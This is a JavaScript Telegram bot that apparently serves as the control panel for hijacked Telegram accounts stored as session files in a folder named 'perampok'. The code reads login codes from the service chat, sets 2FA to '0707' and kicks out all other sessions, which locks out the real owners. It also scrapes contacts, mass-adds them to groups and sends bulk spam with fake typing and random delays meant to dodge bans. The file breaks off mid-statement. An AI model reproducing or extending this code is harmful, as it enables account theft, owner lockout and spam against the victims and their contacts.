const axios = require("axios");
const { Telegraf, Markup } = require("telegraf");
const fs = require("fs");
const path = require("path");
const { Api } = require("telegram");

const { botToken, admins } = require("../config");
const { loadClient, joinGroup } = require("../userbots/clientManager");
const { startAddJob } = require("../queue/addQueue");

// ✅ untuk push dari web/server.js
const { setBot } = require("../utils/botPush");
const bulkEngine = require("../broadcast/bulk/bulkEngine");
const bulkState = require("../broadcast/bulk/bulkState");
const bulkPayload = require("../broadcast/bulk/bulkPayload");
const bulkSession = require("../broadcast/bulk/bulkSession");
const bulkKeyboard = require("../broadcast/bulk/bulkKeyboard");

const bot = new Telegraf(botToken);
setBot(bot); // ✅ register instance bot untuk push update

const { set2FA0707 } = require("../utils/security");

/* ================= ADMIN ONLY ================= */
bot.use(async (ctx, next) => {
  const uid = ctx.from?.id;
  if (!admins.includes(uid)) return;
  return next();
});

/* ================= STATE ================= */
const state = {};
function getState(id) {
  if (!state[id]) state[id] = {};
  return state[id];
}

/* ================= SAFE EDIT (ANTI "message is not modified") ================= */
async function safeEditText(ctx, text, extra) {
  try {
    return await ctx.editMessageText(text, extra);
  } catch (e) {
    const msg = String(
      e?.response?.description || e?.description || e?.message || e,
    );

    // ✅ ini error normal kalau refresh tapi konten sama persis
    if (msg.includes("message is not modified")) return;

    // ✅ kadang terjadi kalau message sudah tidak bisa diedit / hilang
    if (msg.includes("message to edit not found")) return;

    // lainnya biar tetap kelihatan (jangan disenyapkan)
    throw e;
  }
}

/* ================= LIST AKUN (SORT BY createdAt) ================= */
function listAccounts() {
  const dir = path.join(__dirname, "../perampok");
  if (!fs.existsSync(dir)) return [];

  const files = fs.readdirSync(dir);

  // session = sumber utama
  const sessions = files
    .filter((f) => f.endsWith(".session"))
    .map((f) => f.replace(".session", ""));

  const result = [];

  for (const phone of sessions) {
    const jsonPath = path.join(dir, `${phone}.json`);
    const sessionPath = path.join(dir, `${phone}.session`);

    let createdAt = 0;

    // Ambil createdAt dari json kalau ada
    if (fs.existsSync(jsonPath)) {
      try {
        const meta = JSON.parse(fs.readFileSync(jsonPath));
        createdAt = meta.createdAt || 0;
      } catch {}
    }

    // Fallback: waktu file session dibuat/modified
    if (!createdAt && fs.existsSync(sessionPath)) {
      try {
        createdAt = fs.statSync(sessionPath).mtimeMs;
      } catch {}
    }

    result.push({ phone, createdAt });
  }

  // Sort ASC (yang paling awal masuk = nomor 1)
  result.sort((a, b) => a.createdAt - b.createdAt);

  return result;
}

function parseBulkRangeInput(input, total) {
  const raw = String(input || "")
    .trim()
    .toLowerCase();

  if (!raw) return { error: "Range akun tidak boleh kosong." };

  if (raw === "all" || raw === "semua") {
    if (total < 1) return { error: "Belum ada akun yang tersedia." };
    return { value: "all" };
  }

  const single = raw.match(/^(\d+)$/);
  if (single) {
    const n = parseInt(single[1], 10);
    if (n < 1 || n > total) {
      return { error: `Nomor akun harus antara 1 sampai ${total}.` };
    }
    return { value: { start: n, end: n } };
  }

  const range = raw.match(/^(\d+)\s*[-:]\s*(\d+)$/);
  if (range) {
    const start = parseInt(range[1], 10);
    const end = parseInt(range[2], 10);

    if (start < 1 || end < 1 || start > end) {
      return { error: "Format range tidak valid. Contoh benar: 1-20." };
    }
    if (end > total) {
      return { error: `Akun maksimal ${total}.` };
    }

    return { value: { start, end } };
  }

  return { error: "Format range salah. Pakai `all` atau `1-20`." };
}

function buildBulkConfirmText() {
  const current = bulkState.getState();
  const payload = bulkPayload.get();
  const selected = bulkSession.getSelectedAccounts();

  const payloadType = !payload
    ? "Belum ada"
    : payload.type === "photo"
      ? "Foto"
      : "Teks";

  const limitLabel =
    typeof current.limitPerAccount === "number"
      ? current.limitPerAccount
      : "ALL";

  const rangeLabel =
    current.accountRange === "all"
      ? "ALL"
      : current.accountRange
        ? `${current.accountRange.start}-${current.accountRange.end}`
        : "-";

  return (
    "Bulk Broadcast siap dijalankan.\n" +
    `Payload: ${payloadType}\n` +
    `Delay: ${Math.floor((current.delayMs || 0) / 1000)}s\n` +
    `Range akun: ${rangeLabel}\n` +
    `Limit per akun: ${limitLabel}\n` +
    `Akun terpilih: ${selected.length}`
  );
}

function buildBulkProgressText() {
  const s = bulkState.getState();
  return (
    "Bulk Broadcast status\n" +
    `State: ${s.state}\n` +
    `Akun: ${s.currentAccountIndex}/${s.totalAccounts}\n` +
    `Sent: ${s.stats?.sent || 0}\n` +
    `Failed: ${s.stats?.failed || 0}`
  );
}

function cleanupBulkPayload() {
  const payload = bulkPayload.get();

  if (
    payload &&
    payload.type === "photo" &&
    payload.filePath &&
    fs.existsSync(payload.filePath)
  ) {
    fs.unlinkSync(payload.filePath);
  }

  bulkPayload.clear();
}

function shouldPromptManual2FA(errorMessage) {
  const msg = String(errorMessage || "").toLowerCase();
  return (
    msg.includes("password_hash_invalid") ||
    msg.includes("password lama tidak ditemukan")
  );
}

/* ================= RENDER MENU (START/REFRESH) ================= */
const PAGE_SIZE = 50;

async function sendAccountMenu(ctx, edit = false, page = 1) {
  const accounts = listAccounts(); // [{phone, createdAt}]
  const total = accounts.length;

  if (!total) {
    const text = "❌ Belum ada akun terdaftar.";
    if (edit) return safeEditText(ctx, text);
    return ctx.reply(text);
  }

  const totalPages = Math.ceil(total / PAGE_SIZE);
  if (page < 1) page = 1;
  if (page > totalPages) page = totalPages;

  const start = (page - 1) * PAGE_SIZE;
  const end = start + PAGE_SIZE;

  const slice = accounts.slice(start, end);

  const rows = slice.map((acc, idx) => {
    const globalIndex = start + idx + 1; // nomor urut asli
    return [
      Markup.button.callback(
        `(${globalIndex}) 📱 ${acc.phone}`,
        `akun:${acc.phone}`,
      ),
      Markup.button.callback("❌", `delakun:${acc.phone}`),
    ];
  });

  // ✅ tombol navigasi bawah
  const navRow = [];

  if (page > 1)
    navRow.push(
      Markup.button.callback("⬅️ Sebelumnya", `acc_page:${page - 1}`),
    );
  navRow.push(Markup.button.callback("🔄 Refresh", `refresh_accounts:${page}`));
  if (page < totalPages)
    navRow.push(
      Markup.button.callback("➡️ Berikutnya", `acc_page:${page + 1}`),
    );

  rows.push([
    Markup.button.callback("📢 Bulk Broadcast", `menu_bulk_broadcast:${page}`),
  ]);
  rows.push(navRow);

  const text = `📱 Daftar akun: (${total} akun)\nHalaman ${page}/${totalPages}`;

  if (edit) {
    return safeEditText(ctx, text, Markup.inlineKeyboard(rows));
  } else {
    return ctx.reply(text, Markup.inlineKeyboard(rows));
  }
}

/* ================= START ================= */
bot.start(async (ctx) => {
  await sendAccountMenu(ctx, false, 1);
});

/* ================= REFRESH BUTTON ================= */
bot.action(/refresh_accounts:(\d+)/, async (ctx) => {
  const page = parseInt(ctx.match[1], 10) || 1;

  const s = getState(ctx.from.id);
  s.page = page; // ✅ simpan page terakhir

  // cb query harus dijawab biar UI ga loading lama
  await ctx.answerCbQuery("🔄 Refresh...");

  // ✅ aman walau sama persis
  await sendAccountMenu(ctx, true, page);
});

/* ================= NAVIGASI HALAMAN ================= */
bot.action(/acc_page:(\d+)/, async (ctx) => {
  const page = parseInt(ctx.match[1], 10) || 1;

  const s = getState(ctx.from.id);
  s.page = page; // ✅ simpan page terakhir

  await ctx.answerCbQuery("📄 Memuat...");
  await sendAccountMenu(ctx, true, page);
});

/* ================= HAPUS AKUN ================= */
bot.action(/delakun:(.+)/, async (ctx) => {
  const phone = ctx.match[1];
  const base = path.join(__dirname, "../perampok");

  fs.rmSync(path.join(base, `${phone}.session`), { force: true });
  fs.rmSync(path.join(base, `${phone}.json`), { force: true });

  await ctx.answerCbQuery("🗑 Dihapus");
  await ctx.reply(`🗑 Akun ${phone} dihapus`);

  const s = getState(ctx.from.id);
  await sendAccountMenu(ctx, true, s.page || 1); // ✅ refresh list akun tanpa reply /start
});

/* ================= PILIH AKUN (INFO LENGKAP) ================= */
bot.action(/akun:(.+)/, async (ctx) => {
  const phone = ctx.match[1];
  const s = getState(ctx.from.id);

  s.account = phone;
  s.step = "ACCOUNT_MENU";
  s.page = s.page || 1;

  await ctx.answerCbQuery();

  try {
    const client = await loadClient(phone);

    const contactsRes = await client.invoke(
      new Api.contacts.GetContacts({ hash: 0 }),
    );
    const users = contactsRes.users || [];
    const totalContacts = users.length;
    const mutualContacts = users.filter((u) => u?.mutualContact).length;
    const nonMutualContacts = totalContacts - mutualContacts;

    let otp = "Tidak ditemukan";
    try {
      const msgs = await client.getMessages(777000, { limit: 5 });
      for (const m of msgs) {
        const match = m.message?.match(/\b(\d{5,6})\b/);
        if (match) {
          otp = match[1];
          break;
        }
      }
    } catch {}

    const metaPath = path.join(__dirname, `../perampok/${phone}.json`);
    let last2fa = "-";

    if (fs.existsSync(metaPath)) {
      try {
        const meta = JSON.parse(fs.readFileSync(metaPath, "utf-8"));
        // Ambil dari field 'password' yang baru kita buat tadi
        last2fa = meta.password || "-";
      } catch (e) {
        last2fa = "Error read JSON";
      }
    }

    await safeEditText(
      ctx,
      `📱 Akun aktif
Nomor: ${phone}
Two-Factor Password: ${last2fa}
Jumlah Kontak: ${totalContacts}
Mutual: ${mutualContacts}
Non-Mutual: ${nonMutualContacts}
Kode Verifikasi: ${otp}

Pilih menu:`,
      Markup.inlineKeyboard([
        [Markup.button.callback("📣 Broadcast", "menu_broadcast")],
        [Markup.button.callback("👥 Sedot Kontak", "menu_add_group")],
        [Markup.button.callback("🗑 Hapus Sesi Lain", "menu_logout_others")],
        [Markup.button.callback("🔐 Set 2FA (0707)", `action_set2fa:${phone}`)],
        [Markup.button.callback("⬅️ Kembali", "menu_back")],
      ]),
    );
  } catch (e) {
    console.log("INFO ERROR:", e.message);
    await ctx.reply("❌ Gagal mengambil info akun");
  }
});

/* ================= MENU ================= */

bot.action("add_nonmutual_manual", async (ctx) => {
  const s = getState(ctx.from.id);
  await ctx.answerCbQuery();

  s.step = "WAIT_NONMUTUAL_LIST";

  await ctx.reply(
    "😈 Kirim list target (username/userId/link), 1 per baris.\n" +
      "Contoh:\n@user1\n@user2\n123456789\nhttps://t.me/user3\n\n" +
      "⚠️ Pastikan ini orang yang *udah minta* di-add. Nanti ada preview + confirm.",
  );
});

bot.action("menu_back", async (ctx) => {
  const s = getState(ctx.from.id);
  s.step = null;

  await ctx.answerCbQuery();
  await sendAccountMenu(ctx, true, s.page || 1);
});

bot.action("menu_add_group", async (ctx) => {
  const s = getState(ctx.from.id);
  s.step = "WAIT_GROUP";
  await ctx.answerCbQuery();
  await ctx.reply("🔗 Kirim link atau username grup:");
});

bot.action("menu_broadcast", async (ctx) => {
  const s = getState(ctx.from.id);
  s.step = "WAIT_BROADCAST_MESSAGE";
  await ctx.answerCbQuery();
  await ctx.reply(`📣 Kirim pesan yang ingin di-broadcast:`);
});

bot.action(/menu_bulk_broadcast:(\d+)/, async (ctx) => {
  const page = parseInt(ctx.match[1], 10) || 1;
  const s = getState(ctx.from.id);
  s.page = page;

  if (bulkEngine.isRunning() || bulkState.isPaused() || bulkState.isRunning()) {
    await ctx.answerCbQuery("Bulk sedang berjalan");
    const keyboard = bulkState.isPaused()
      ? bulkKeyboard.pausedKeyboard()
      : bulkKeyboard.runningKeyboard();
    await ctx.reply(buildBulkProgressText(), keyboard);
    return;
  }

  const accounts = listAccounts().map((acc) => acc.phone);
  if (!accounts.length) {
    await ctx.answerCbQuery("Akun kosong");
    await ctx.reply("Tidak ada akun untuk bulk broadcast.");
    return;
  }

  bulkState.reset();
  cleanupBulkPayload();
  bulkSession.reset();
  bulkSession.setAllAccounts(accounts);
  bulkState.setState(bulkState.STATES.WAIT_PAYLOAD);

  s.step = "BULK_WAIT_PAYLOAD";

  await ctx.answerCbQuery();
  await ctx.reply(
    `Bulk Broadcast\nAkun tersedia: ${accounts.length}\nKlik tombol di bawah lalu kirim payload.`,
    bulkKeyboard.startKeyboard(),
  );
});

bot.action("bulk:create", async (ctx) => {
  const s = getState(ctx.from.id);

  if (bulkEngine.isRunning() || bulkState.isRunning() || bulkState.isPaused()) {
    await ctx.answerCbQuery("Bulk sedang berjalan");
    return;
  }

  bulkState.setState(bulkState.STATES.WAIT_PAYLOAD);
  s.step = "BULK_WAIT_PAYLOAD";

  await ctx.answerCbQuery("Kirim payload");
  await safeEditText(
    ctx,
    "Kirim payload bulk berupa teks atau foto + caption.",
    Markup.inlineKeyboard([
      [Markup.button.callback("❌ Batal", "bulk:cancel")],
    ]),
  );
});

bot.action(/bulk:delay:(\d+)/, async (ctx) => {
  const s = getState(ctx.from.id);
  const current = bulkState.getState();

  if (current.state !== bulkState.STATES.WAIT_DELAY) {
    await ctx.answerCbQuery("Step delay belum aktif");
    return;
  }

  const seconds = parseInt(ctx.match[1], 10);
  if (!Number.isFinite(seconds) || seconds < 0) {
    await ctx.answerCbQuery("Delay tidak valid");
    return;
  }

  const accounts = listAccounts().map((acc) => acc.phone);
  if (!accounts.length) {
    await ctx.answerCbQuery("Akun kosong");
    bulkState.reset();
    cleanupBulkPayload();
    bulkSession.reset();
    s.step = null;
    await ctx.reply("Tidak ada akun untuk diproses.");
    return;
  }

  bulkSession.setAllAccounts(accounts);
  bulkState.setState(bulkState.STATES.WAIT_ACCOUNT_RANGE, {
    delayMs: seconds * 1000,
  });

  s.step = "BULK_WAIT_RANGE";

  await ctx.answerCbQuery(`Delay ${seconds}s`);
  await safeEditText(
    ctx,
    "Ketik range akun untuk bulk.\nContoh: all atau 1-20",
    Markup.inlineKeyboard([
      [Markup.button.callback("❌ Batal", "bulk:cancel")],
    ]),
  );
});

bot.action(/bulk:limit:(all|\d+)/, async (ctx) => {
  const s = getState(ctx.from.id);
  const current = bulkState.getState();

  if (current.state !== bulkState.STATES.WAIT_LIMIT) {
    await ctx.answerCbQuery("Step limit belum aktif");
    return;
  }

  const rawLimit = String(ctx.match[1]).toLowerCase();
  const limitPerAccount = rawLimit === "all" ? "ALL" : parseInt(rawLimit, 10);

  if (
    rawLimit !== "all" &&
    (!Number.isFinite(limitPerAccount) || limitPerAccount < 1)
  ) {
    await ctx.answerCbQuery("Limit tidak valid");
    return;
  }

  bulkState.setState(bulkState.STATES.CONFIRM, { limitPerAccount });
  s.step = "BULK_CONFIRM";

  await ctx.answerCbQuery("Limit diset");
  await safeEditText(
    ctx,
    buildBulkConfirmText(),
    bulkKeyboard.confirmKeyboard(),
  );
});

bot.action("bulk:start", async (ctx) => {
  const s = getState(ctx.from.id);
  const current = bulkState.getState();

  if (current.state !== bulkState.STATES.CONFIRM) {
    await ctx.answerCbQuery("Bulk belum siap dijalankan");
    return;
  }

  if (bulkEngine.isRunning()) {
    await ctx.answerCbQuery("Bulk sedang berjalan");
    return;
  }

  s.step = "BULK_RUNNING";

  await ctx.answerCbQuery("Bulk dimulai");
  await safeEditText(
    ctx,
    buildBulkProgressText(),
    bulkKeyboard.runningKeyboard(),
  );

  const chatId = ctx.chat.id;
  bulkEngine
    .start()
    .then(async () => {
      const finalText = buildBulkProgressText();
      await ctx.telegram.sendMessage(chatId, finalText);
      cleanupBulkPayload();
      bulkSession.reset();
      bulkState.reset();

      const ownerState = getState(ctx.from.id);
      await sendAccountMenu(ctx, false, ownerState.page || 1);
    })
    .catch(async (e) => {
      bulkEngine.stop();
      await ctx.telegram.sendMessage(
        chatId,
        `Bulk gagal dijalankan: ${e.message || e}`,
      );
      cleanupBulkPayload();
      bulkSession.reset();
      bulkState.reset();
    });
});

bot.action("bulk:pause", async (ctx) => {
  if (!bulkEngine.isRunning()) {
    await ctx.answerCbQuery("Bulk tidak berjalan");
    return;
  }

  bulkEngine.pause();
  await ctx.answerCbQuery("Bulk di-pause");
  await safeEditText(
    ctx,
    buildBulkProgressText(),
    bulkKeyboard.pausedKeyboard(),
  );
});

bot.action("bulk:resume", async (ctx) => {
  if (!bulkEngine.isRunning()) {
    await ctx.answerCbQuery("Bulk tidak berjalan");
    return;
  }

  bulkEngine.resume();
  await ctx.answerCbQuery("Bulk dilanjutkan");
  await safeEditText(
    ctx,
    buildBulkProgressText(),
    bulkKeyboard.runningKeyboard(),
  );
});

bot.action("bulk:stop", async (ctx) => {
  if (!bulkEngine.isRunning()) {
    await ctx.answerCbQuery("Bulk tidak berjalan");
    return;
  }

  bulkEngine.stop();
  await ctx.answerCbQuery("Stop diminta");
  await safeEditText(
    ctx,
    buildBulkProgressText(),
    Markup.inlineKeyboard([
      [Markup.button.callback("❌ Tutup", "bulk:cancel")],
    ]),
  );
});

bot.action("bulk:cancel", async (ctx) => {
  const s = getState(ctx.from.id);

  if (bulkEngine.isRunning()) {
    bulkEngine.stop();
  }

  s.step = null;
  cleanupBulkPayload();
  bulkSession.reset();
  bulkState.reset();

  await ctx.answerCbQuery("Bulk dibatalkan");
  await sendAccountMenu(ctx, true, s.page || 1);
});

/* ================= REVISI HAPUS SESI LAIN ================= */
bot.action("menu_logout_others", async (ctx) => {
  const s = getState(ctx.from.id);
  const phone = s.account;

  if (!phone) return ctx.answerCbQuery("❌ Sesi tidak ditemukan");

  await ctx.answerCbQuery("⏳ Memproses penghapusan sesi lain...");

  try {
    // Memanggil fungsi baru dari clientManager
    const {
      terminateOtherSessions,
      disconnectClient,
    } = require("../userbots/clientManager");

    await terminateOtherSessions(phone);

    await ctx.reply(
      `✅ Berhasil! Semua sesi lain untuk nomor ${phone} telah dikeluarkan.`,
    );

    // ANTI-TIMEOUT: Putus koneksi setelah aksi selesai agar tidak idle/menggantung
    await disconnectClient(phone);

    // Kembali ke menu akun
    await sendAccountMenu(ctx, false, s.page || 1);
  } catch (e) {
    await ctx.reply("❌ Gagal menghapus sesi: " + e.message);
  }
});

/* ================= REVISI BROADCAST (ANTI TIMEOUT) ================= */
// Pada bagian startBroadcastJob, pastikan blok finally menggunakan pembersihan agresif
async function startBroadcastJob(ctx, mode, phone) {
  // ... kode broadcast sebelumnya ...
  try {
    // ... logic pengiriman pesan ...
  } catch (error) {
    await ctx.reply("❌ Terjadi kesalahan: " + error.message);
  } finally {
    // ANTI-TIMEOUT: Langsung hancurkan instance client setelah broadcast selesai
    const { disconnectClient } = require("../userbots/clientManager");
    setTimeout(async () => {
      try {
        await disconnectClient(phone);
        console.log(
          `[CLEANUP] Koneksi ${phone} ditutup untuk mencegah timeout.`,
        );
      } catch (err) {}
    }, 500);
  }
}

/* ================= MESSAGE HANDLER ================= */

function normalizeTargetLine(x) {
  x = String(x || "").trim();
  if (!x) return null;

  // buang prefix link t.me
  x = x
    .replace("https://t.me/", "")
    .replace("http://t.me/", "")
    .replace("t.me/", "")
    .trim();

  // buang slash sisa
  x = x.replace(/\//g, "").trim();

  // hapus @
  if (x.startsWith("@")) x = x.slice(1);

  // numeric id
  if (/^\d+$/.test(x)) return x;

  // username telegram valid
  if (/^[a-zA-Z0-9_]{3,32}$/.test(x)) return x;

  return null;
}

async function downloadBotPhoto(ctx, fileId) {
  const fileLink = await ctx.telegram.getFileLink(fileId);

  const uploadDir = path.join(__dirname, "../uploads");
  if (!fs.existsSync(uploadDir)) {
    fs.mkdirSync(uploadDir, { recursive: true });
  }

  const filePath = path.join(
    uploadDir,
    `${Date.now()}_${path.basename(fileLink.pathname)}`,
  );

  const res = await axios.get(fileLink.href, { responseType: "stream" });

  await new Promise((resolve, reject) => {
    const w = fs.createWriteStream(filePath);
    res.data.pipe(w);
    w.on("finish", resolve);
    w.on("error", reject);
  });

  return filePath;
}

bot.on("message", async (ctx) => {
  // ===============================
  // PATCH FOTO UNTUK SINGLE BROADCAST
  // ===============================
  if (ctx.message?.photo) {
    try {
      const photo = ctx.message.photo[ctx.message.photo.length - 1];
      const localPath = await downloadBotPhoto(ctx, photo.file_id);
      ctx.message.photoPath = localPath;
    } catch (e) {
      console.log("Download photo failed:", e.message);
    }
  }

  // ✅ TAMBAHKAN INI
  const s = getState(ctx.from.id);
  const bulkCurrent = bulkState.getState();

  if (s.step === "WAIT_SET2FA_OLD_PASSWORD") {
    const text = String(ctx.message?.text || "").trim();
    const phone = s.set2faPhone;

    if (!text) {
      await ctx.reply(
        "Kirim password lama dalam bentuk teks, atau ketik BATAL.",
      );
      return;
    }

    if (text.toUpperCase() === "BATAL") {
      s.step = null;
      s.set2faPhone = null;
      await ctx.reply("❌ Set 2FA dibatalkan.");
      return;
    }

    if (!phone) {
      s.step = null;
      s.set2faPhone = null;
      await ctx.reply(
        "❌ Sesi set 2FA tidak valid. Coba klik tombol 2FA lagi.",
      );
      return;
    }

    await ctx.reply("⏳ Mencoba verifikasi password lama...");

    try {
      const result = await set2FA0707(await loadClient(phone), phone, {
        currentPassword: text,
      });

      if (result.success) {
        s.step = null;
        s.set2faPhone = null;
        await ctx.reply(`✅ 2FA untuk ${phone} berhasil diatur ke "0707".`);
      } else if (shouldPromptManual2FA(result.error)) {
        await ctx.reply(
          "❌ Password lama salah. Coba kirim lagi, atau ketik BATAL untuk batal.",
        );
      } else {
        s.step = null;
        s.set2faPhone = null;
        await ctx.reply(
          `❌ Gagal mengatur 2FA untuk ${phone}: ${result.error}`,
        );
      }
    } catch (e) {
      await ctx.reply(
        `❌ Terjadi kesalahan saat verifikasi password lama: ${e.message}`,
      );
    }
    return;
  }

  if (bulkCurrent.state === bulkState.STATES.WAIT_PAYLOAD) {
    if (ctx.message?.text) {
      bulkPayload.saveText(ctx.message.text);
      bulkState.setState(bulkState.STATES.WAIT_DELAY);
      s.step = "BULK_WAIT_DELAY";

      await ctx.reply(
        "Payload disimpan. Pilih delay antar pesan:",
        bulkKeyboard.delayKeyboard(),
      );
      return;
    }

    if (ctx.message?.photo) {
      if (!ctx.message.photoPath) {
        await ctx.reply("Foto tidak valid. Coba kirim ulang.");
        return;
      }

      bulkPayload.savePhoto({
        filePath: ctx.message.photoPath,
        caption: ctx.message.caption || "",
      });
      bulkState.setState(bulkState.STATES.WAIT_DELAY);
      s.step = "BULK_WAIT_DELAY";

      await ctx.reply(
        "Payload foto disimpan. Pilih delay antar pesan:",
        bulkKeyboard.delayKeyboard(),
      );
      return;
    }

    await ctx.reply("Kirim payload berupa teks atau foto + caption.");
    return;
  }

  if (bulkCurrent.state === bulkState.STATES.WAIT_ACCOUNT_RANGE) {
    if (!ctx.message?.text) {
      await ctx.reply("Kirim range akun dalam teks. Contoh: all atau 1-20");
      return;
    }

    const accounts = listAccounts().map((acc) => acc.phone);
    bulkSession.setAllAccounts(accounts);

    const parsed = parseBulkRangeInput(ctx.message.text, accounts.length);
    if (parsed.error) {
      await ctx.reply(`${parsed.error}\nContoh: all atau 1-20`);
      return;
    }

    try {
      bulkSession.selectRange(parsed.value);
    } catch (e) {
      await ctx.reply(`Range akun gagal diproses: ${e.message}`);
      return;
    }

    bulkState.setState(bulkState.STATES.WAIT_LIMIT, {
      accountRange: parsed.value,
    });

    const selected = bulkSession.getSelectedAccounts();
    s.step = "BULK_WAIT_LIMIT";

    await ctx.reply(
      `Range diterima. Akun terpilih: ${selected.length}\nPilih limit kontak per akun:`,
      bulkKeyboard.limitKeyboard(),
    );
    return;
  }

  // ===== KODE LAMA DI BAWAH INI TIDAK DIUBAH =====

  // ===== Non-mutual semi manual: terima list =====
  if (s.step === "WAIT_NONMUTUAL_LIST") {
    const raw = ctx.message.text || "";
    const lines = raw.split(/\r?\n/).map(normalizeTargetLine).filter(Boolean);

    const uniq = [...new Set(lines)];

    if (!uniq.length) {
      await ctx.reply(
        "❌ List kosong / format salah. Kirim lagi ya (1 baris 1 target).",
      );
      return;
    }

    const HARD_CAP = 30; // biar aman & gak kebablasan
    s.nonMutualTargets = uniq.slice(0, HARD_CAP);

    s.step = "WAIT_NONMUTUAL_CONFIRM";

    await ctx.reply(
      `🧾 Preview target: ${s.nonMutualTargets.length} (max ${HARD_CAP})\n` +
        `Contoh:\n` +
        s.nonMutualTargets
          .slice(0, 10)
          .map((t) => `- ${t}`)
          .join("\n") +
        `\n\nKetik: IZIN\nuntuk mulai. Atau ketik: BATAL`,
    );
    return;
  }

  // ===== Non-mutual semi manual: confirm =====
  if (s.step === "WAIT_NONMUTUAL_CONFIRM") {
    const txt = (ctx.message.text || "").trim().toUpperCase();

    if (txt === "BATAL") {
      s.step = "READY_ADD";
      await ctx.reply("❌ Dibatalkan. Kamu bisa pilih mode lain.");
      return;
    }

    if (txt !== "IZIN") {
      await ctx.reply("⚠️ Ketik IZIN untuk mulai, atau BATAL untuk cancel.");
      return;
    }

    s.step = "ADDING";
    await ctx.reply("🚀 Proses semi-manual dimulai...");

    startAddJob({
      chatId: ctx.chat.id,
      ctx,
      account: s.account,
      users: s.nonMutualTargets, // array string: username / id
      group: s.group,
      mode: "manual_targets",
    });

    return;
  }

  // ===== Broadcast =====
  if (s.step === "WAIT_BROADCAST_MESSAGE") {
    s.broadcastMessage = ctx.message;
    s.step = "WAIT_BROADCAST_TARGET";

    await ctx.reply(
      `Pilih target broadcast:`,
      Markup.inlineKeyboard([
        [Markup.button.callback("1️⃣ Semua kontak", "bc_all")],
        [Markup.button.callback("2️⃣ Kontak mutual", "bc_mutual")],
        [Markup.button.callback("3️⃣ Aktif 7 hari", "bc_active7")],
        [Markup.button.callback("❌ Batal", "bc_cancel")],
      ]),
    );
    return;
  }

  // ===== Add kontak =====
  if (s.step === "WAIT_GROUP") {
    s.group = ctx.message.text;
    s.step = "JOINING";

    await ctx.reply("🚪 Akun sedang join ke grup...");

    try {
      await joinGroup(s.account, s.group);
      await ctx.reply("✅ Akun berhasil join grup");

      const client = await loadClient(s.account);
      const res = await client.invoke(
        new Api.contacts.GetContacts({ hash: 0 }),
      );
      const users = res.users || [];

      const now = Math.floor(Date.now() / 1000);
      const mutual = users.filter((u) => u.mutualContact);
      const active7 = mutual.filter(
        (u) => u.status?.wasOnline && now - u.status.wasOnline <= 7 * 86400,
      );

      s.mutual = mutual;
      s.active7 = active7;

      await ctx.reply(
        `📊 Analisis kontak selesai
Total: ${users.length}
Mutual: ${mutual.length}
Aktif ≤7 hari: ${active7.length}

Pilih mode penambahan:`,
        Markup.inlineKeyboard([
          [
            Markup.button.callback(
              "⚡ Instant (Semua Mutual)",
              "add_instant_all",
            ),
          ],
          [Markup.button.callback("➕ Mode Antrean (Semua)", "add_all")],
          [
            Markup.button.callback(
              "➕ Mode Antrean (Aktif 7 hari)",
              "add_active7",
            ),
          ],
          [Markup.button.callback("❌ Batal", "cancel")],
        ]),
      );

      s.step = "READY_ADD";
    } catch {
      s.step = null;
      await ctx.reply("❌ Gagal join atau analisis grup");
    }
    return;
  }
});

/* ================= ADD CONTACT ================= */
bot.action("add_all", async (ctx) => {
  const s = getState(ctx.from.id);
  await ctx.answerCbQuery();

  s.step = "ADDING";
  await ctx.reply("🚀 Proses add kontak dimulai");

  startAddJob({
    chatId: ctx.chat.id,
    ctx,
    account: s.account,
    users: s.mutual,
    group: s.group,
  });
});

bot.action("add_active7", async (ctx) => {
  const s = getState(ctx.from.id);
  await ctx.answerCbQuery();

  s.step = "ADDING";
  await ctx.reply("🚀 Proses add kontak dimulai");

  startAddJob({
    chatId: ctx.chat.id,
    ctx,
    account: s.account,
    users: s.active7,
    group: s.group,
  });
});

/* ================= ACTION HANDLER INSTANT ================= */

bot.action("add_instant_all", async (ctx) => {
  const s = getState(ctx.from.id);
  const {
    addContactsInstant,
    disconnectClient,
  } = require("../userbots/clientManager");

  if (!s.mutual || s.mutual.length === 0) {
    return ctx.answerCbQuery("❌ Tidak ada kontak mutual untuk di-add");
  }

  await ctx.answerCbQuery("🚀 Memulai Invite Instant...");
  await ctx.reply(`⚡ Mengundang ${s.mutual.length} kontak sekaligus...`);

  try {
    await addContactsInstant(s.account, s.mutual, s.group);
    await ctx.reply(
      `✅ Selesai! Berhasil mengirim permintaan invite untuk ${s.mutual.length} kontak.`,
    );
  } catch (e) {
    await ctx.reply("❌ Gagal invite instant: " + e.message);
  } finally {
    // ANTI-TIMEOUT: Selalu putus koneksi setelah selesai
    await disconnectClient(s.account);
    s.step = "ACCOUNT_MENU";
  }
});

/* ================= BROADCAST (ORIGINAL MANUAL) ================= */
async function startBroadcastJob(ctx, mode, phone) {
  const s = getState(ctx.from.id);
  const { disconnectClient } = require("../userbots/clientManager");

  try {
    const client = await loadClient(phone);

    const res = await client.invoke(new Api.contacts.GetContacts({ hash: 0 }));

    let targets = res.users || [];
    const now = Math.floor(Date.now() / 1000);

    if (mode === "mutual") {
      targets = targets.filter((u) => u.mutualContact);
    }

    if (mode === "active7") {
      targets = targets.filter(
        (u) =>
          u.mutualContact &&
          u.status?.wasOnline &&
          now - u.status.wasOnline <= 7 * 86400,
      );
    }

    let sent = 0;
    for (const u of targets) {
      try {
        // 1. Tambahkan status "Sedang Mengetik" agar terlihat seperti manusia
        await client.invoke(
          new Api.messages.SetTyping({
            peer: u.id,
            action: new Api.SendMessageTypingAction(),
          }),
        );

        // 2. Beri jeda sebentar seolah-olah sedang mengetik (0.5 detik)
        await new Promise((r) => setTimeout(r, 500));

        // 3. Kirim Pesan (Teks atau Foto)
        if (s.broadcastMessage?.text) {
          await client.sendMessage(u.id, { message: s.broadcastMessage.text });
        } else if (s.broadcastMessage?.photoPath) {
          await client.sendFile(u.id, {
            file: s.broadcastMessage.photoPath,
            caption: s.broadcastMessage.caption || "",
          });
        }

        sent++;

        // Ini kunci agar tidak terkena ban karena pola yang terlalu rapi
        const jedaAcak = Math.floor(Math.random() * (700 - 300 + 1) + 300);
        console.log(`[BC] Terkirim ke ${u.id}, jeda: ${jedaAcak}ms`);
        await new Promise((r) => setTimeout(r, jedaAcak));
      } catch (err) {
        console.log(`Gagal kirim ke ${u.id}:`, err.message);

        // Jika terkena FLOOD_WAIT (limit dari Telegram), sebaiknya hentikan proses
        if (err.message.includes("FLOOD_WAIT")) {
          await ctx.reply(
            "⚠️ Terkena Limit Telegram (Flood Wait). Proses dihentikan.",
          );
          break;
        }
      }
    }

    // --- BAGIAN OTOMATISASI MENU ---

    // 1. Berikan laporan akhir
    await ctx.reply(
